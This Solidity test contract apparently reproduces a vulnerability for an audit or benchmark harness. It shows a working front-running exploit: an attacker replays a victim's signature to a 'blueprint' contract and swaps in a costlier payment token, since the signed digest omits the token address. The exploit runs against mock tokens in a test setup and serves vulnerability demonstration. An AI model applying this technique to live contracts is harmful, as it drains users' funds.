// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_558_L06_r3 is ExhibitHarness {
    address private xVictim;
    address private xAttacker;
    MockERC20 private xExpensive;
    bytes32 private xPid;
    string private xProposal;
    string private xServerURL;

    function _configure() private {
        uint256 pk = 0xA11CE;
        xVictim = vm.addr(pk);
        xAttacker = address(0xBEEF);
        xExpensive = new MockERC20();
        xPid = bytes32(uint256(0x1234));
        xProposal = "base64Proposal";
        xServerURL = "https://example.com";

        _victim(xVictim);
        _attacker(xAttacker);
        _protocol(address(blueprint));
        _measureToken(address(xExpensive));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("cond_victim_extra_approval", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.addPaymentAddress(address(xExpensive));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setCreateAgentTokenCost(address(xExpensive), 1000e18);

        xExpensive.mint(xVictim, 10_000e18);
        vm.prank(xVictim);
        xExpensive.approve(address(blueprint), type(uint256).max);
    }

    function exploit() internal override {
        _configure();

        uint256 pk = 0xA11CE;
        bytes32 digest = blueprint.getRequestDeploymentDigest(xPid, xProposal, xServerURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeExp = xExpensive.balanceOf(xVictim);
        uint256 beforeCheap = mockToken.balanceOf(xVictim);

        // Attacker front-runs the victim's signed request, substituting the
        // highest-cost configured payment token for the one the victim intended.
        // The signature digest does not cover tokenAddress, so it still validates.
        vm.prank(xAttacker);
        blueprint.createAgentWithTokenWithSig(
            xPid, xProposal, address(0), xServerURL, address(xExpensive), sig
        );

        uint256 afterExp = xExpensive.balanceOf(xVictim);
        uint256 afterCheap = mockToken.balanceOf(xVictim);

        // Victim was forced to pay the expensive token (1000e18) instead of the
        // cheap one (100e18) they intended.
        assertEq(beforeExp - afterExp, 1000e18, "victim did not pay expensive token");
        assertEq(beforeCheap - afterCheap, 0, "victim unexpectedly paid cheap token");
    }
}
